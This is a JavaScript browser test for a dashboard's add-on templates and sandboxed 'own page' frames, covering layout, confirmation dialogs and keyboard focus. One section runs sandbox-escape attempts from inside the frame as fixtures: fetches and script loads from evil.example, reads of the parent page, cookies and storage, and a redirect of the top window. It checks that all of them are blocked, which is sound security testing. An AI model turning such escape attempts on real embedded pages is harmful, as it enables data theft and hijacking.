// Add-ons made in this workspace: the building kit and the own page (ORCH-4744). Every template of `orch addon new` is
// made and turned on by the person, and its page is looked at in the real dashboard: it is drawn, nothing scrolls
// sideways at 1280, 1920 and 390 pixels, a button asks first and says what happened. Then the own page: it runs in
// the closed frame, its button is asked by orch, a button the view does not offer does nothing, no way out works
// (fetch, picture, the dashboard page, moving its frame or the top window), the keyboard gets out of it, and a page
// that draws nothing is replaced by the normal blocks. Each add-on is turned off, uninstalled and removed at the end.
const fs = require('fs');
const path = require('path');

const TEMPLATES = ['status-board', 'device-list', 'meter-page', 'table', 'pick-and-look', 'own-page'];

module.exports = {
  name: 'Add-ons: templates and own pages of an add-on made in this workspace',
  covers: ['addon.act'],
  async run({ page, base, open, act, must, orch, orchAsPerson, workspace, until, shot, blockedOk }) {
    const dir = path.join(workspace, '.orch', 'own-addons'), made = [];
    const words = f => {   // its own words instead of the template's, as the check asks for
      const p = path.join(dir, f, 'orch-addon.toml');
      fs.writeFileSync(p, fs.readFileSync(p, 'utf8').replace('say in one sentence what it shows or does.', 'the printers and the last jobs.')
        .replace('Say what helpers can do with it (shown in Settings)', 'See the printers').replace('Say what helpers cannot do while it is off', 'Nobody sees the printers'));
    };
    const yes = name => {
      const { hash } = JSON.parse(orch('addon', 'add', name, '--preview', '--json'));
      orchAsPerson('addon', 'add', name, '--yes', '--expect', hash);
    };
    const fits = async what => {
      const was = page.viewportSize();
      for (const [width, height] of [[1280, 800], [1920, 1080], [390, 844]]) {
        await page.setViewportSize({ width, height });
        await page.waitForTimeout(300);
        const over = await page.evaluate(() => document.documentElement.scrollWidth - innerWidth);
        must(over <= 0, `${what} scrolls sideways by ${over} px at ${width}`);
      }
      await page.setViewportSize(was);
    };
    const blocks = page.locator('#addon-blocks');
    try {
      await open('#home');
      for (const t of TEMPLATES) {
        orch('addon', 'new', 'kit-' + t, '--template', t, '--title', t === 'own-page' ? 'My printers' : 'Printers');
        made.push('kit-' + t);
        words('kit-' + t);
        yes('kit-' + t);
      }
      await until(s => TEMPLATES.every(t => (s.addons || []).some(a => a.name === 'kit-' + t)), 'the made add-ons on');
      for (const t of TEMPLATES.slice(0, 5)) {
        await open('#addon/kit-' + t);
        await blocks.getByText(t === 'table' ? 'Nightly copy' : 'Office printer').first().waitFor({ timeout: 30000 });
        await fits(t);
        await shot(t);
      }

      // a button of the kit asks first, says what will happen, and then what happened
      await open('#addon/kit-status-board');
      await blocks.getByRole('button', { name: 'Restart Office printer' }).click();
      const ask = page.locator('dialog[open]');
      must(/Restart Office printer\?/.test(await ask.innerText()) && /two minutes/.test(await ask.innerText()), 'the question does not say what happens');
      await act('addon.act', () => ask.getByRole('button', { name: 'Restart', exact: true }).click());
      await page.getByText('Sample only: Office printer was not restarted.').waitFor({ timeout: 15000 });

      // ---- the own page
      await open('#addon/kit-own-page');
      const frame = page.frameLocator('.vb-frame'), inside = () => page.frames().find(f => f.url().includes('/api/own-page/kit-own-page/'));
      await frame.getByText('Office printer').waitFor({ timeout: 20000 });
      must(/Office printer: Ink low/.test(await page.locator('.vb-ownline').innerText()), 'orch does not say above the page what is wrong');
      await page.waitForFunction(() => document.querySelector('.vb-frame').clientHeight > 200);
      await fits('the own page');
      await shot('own-page');
      const sent = [];
      page.on('request', r => { if (r.method() === 'POST' && /addon\.act/.test(r.postData() || '')) sent.push(JSON.parse(r.postData()).args); });
      // without a click or a key before it, a page's own request is dropped: it cannot throw questions at anyone
      // (every call from the test counts as a click for 5 seconds: the page asks by itself, and nothing touches it until then)
      await inside().evaluate(() => { setTimeout(() => { document.body.dataset.clicked = String(navigator.userActivation.isActive); orch.act('restart', 'printer'); }, 6000); });
      await new Promise(r => setTimeout(r, 6700));
      must(await inside().evaluate(() => document.body.dataset.clicked) === 'false', 'the test itself counted as a click');
      must(await ask.count() === 0, 'an own page asked a question without a click');
      await frame.getByRole('button', { name: 'Restart' }).first().click();
      await ask.getByText('Restart Office printer?').waitFor({ timeout: 5000 });
      await ask.getByRole('button', { name: 'Keep it' }).click();
      await ask.waitFor({ state: 'detached', timeout: 5000 }).catch(() => {});
      must(sent.length === 0, 'the own page ran a command without a yes');
      await inside().evaluate(() => { orch.act('erase', 'printer'); orch.act('restart', 'nobody'); orch.act('restart', '__proto__'); });
      await page.waitForTimeout(500);
      must(sent.length === 0 && await ask.count() === 0, 'a button the view does not offer did something');
      await act('addon.act', () => frame.getByRole('button', { name: 'Check again' }).first().click());
      must(sent.length === 1 && sent[0].verb === 'check' && sent[0].target === 'printer', 'Check again sent something else: ' + JSON.stringify(sent));

      // the keyboard goes through the frame and out again
      await frame.getByRole('button').last().focus();
      await page.keyboard.press('Tab');
      must(await page.evaluate(() => !document.activeElement || document.activeElement.tagName !== 'IFRAME'), 'the keyboard stays inside the own page');

      // ---- the ways out, all closed
      blockedOk();
      const out = [];
      await page.context().route(u => u.origin !== new URL(base).origin && /^https?:$/.test(u.protocol), r => { out.push(r.request().url()); return r.abort(); });
      const at = page.url();
      const got = await inside().evaluate(async origin => {
        const res = {}, t = async (k, f) => { try { res[k] = 'open: ' + String(await Promise.race([f(), new Promise((_, no) => setTimeout(no, 1200))])).slice(0, 60); } catch { res[k] = 'closed'; } };
        const load = (tag, src) => () => new Promise((ok, no) => { const e = document.createElement(tag); e.onload = () => ok('loaded'); e.onerror = no; e.src = src; document.body.append(e); });
        await Promise.all([
          t('fetch outside', () => fetch('https://evil.example/x')), t('fetch the dashboard', () => fetch(origin + '/api/state')),
          t('picture', load('img', 'https://evil.example/x.png')), t('script', load('script', 'https://evil.example/x.js')),
          t('parent page', () => parent.document.title), t('storage', () => localStorage.length), t('cookie', () => { if (!document.cookie) throw 0; return document.cookie; }),
          t('peer connection', () => new RTCPeerConnection()), t('top window', () => { top.location = 'https://evil.example/top'; throw 0; }),
        ]);
        return res;
      }, base);
      must(Object.values(got).every(v => v === 'closed'), 'an own page got out: ' + JSON.stringify(got));
      must(page.url() === at, 'an own page moved the dashboard');
      await inside().evaluate(() => { location.href = 'https://evil.example/moved'; }).catch(() => {});
      await page.getByText('The own page did not open.').waitFor({ timeout: 8000 });   // it moved itself: closed for good
      must(out.length === 0, 'an own page reached outside: ' + out.join(' '));

      // ---- a page that draws nothing: the normal blocks, said plainly, with a way to try again
      const file = path.join(dir, 'kit-own-page', 'page.html');
      fs.writeFileSync(file, '<p>never draws</p><!-- orch.show( -->');
      yes('kit-own-page');
      await until(s => (s.addons || []).some(a => a.name === 'kit-own-page'), 'the changed add-on on');
      await open('#home');
      await open('#addon/kit-own-page');
      await page.reload();
      await page.getByText('The own page did not open. Below is the same add-on, drawn by orch.').waitFor({ timeout: 20000 });
      await blocks.getByRole('button', { name: 'Restart Office printer' }).waitFor({ timeout: 5000 });
      await shot('own-page-not-open');
      await page.getByRole('button', { name: 'Open it again' }).click();
      await page.locator('.vb-frame').waitFor({ timeout: 5000 });

      // ---- a page that never stops: its tab hangs, but the next visit is not caught again
      fs.writeFileSync(file, '<script>orch.show(() => { for (;;); })</script>');
      await open('#home');
      yes('kit-own-page');
      // a tab opened before the server knows says "turned off" and asks again only after more than 20 s
      await until(s => (s.addons || []).some(a => a.name === 'kit-own-page'), 'the looping add-on on');
      const stuck = await page.context().newPage();
      await stuck.goto(base + '/#addon/kit-own-page', { waitUntil: 'commit' });
      await page.waitForFunction(() => localStorage.getItem('orch-own-opening') === 'kit-own-page/page.html', null, { timeout: 20000 });
      await page.waitForTimeout(1500);
      await stuck.close({ runBeforeUnload: false });
      await page.reload();
      await open('#addon/kit-own-page');
      await page.getByText('The own page did not open. Below is the same add-on, drawn by orch.').waitFor({ timeout: 20000 });
    } finally {
      for (const n of made) {
        try { orchAsPerson('addon', 'remove', n); } catch { /* not on */ }
        try { orchAsPerson('addon', 'uninstall', n); } catch { /* not installed */ }
        fs.rmSync(path.join(dir, n), { recursive: true, force: true });
      }
    }
  },
};
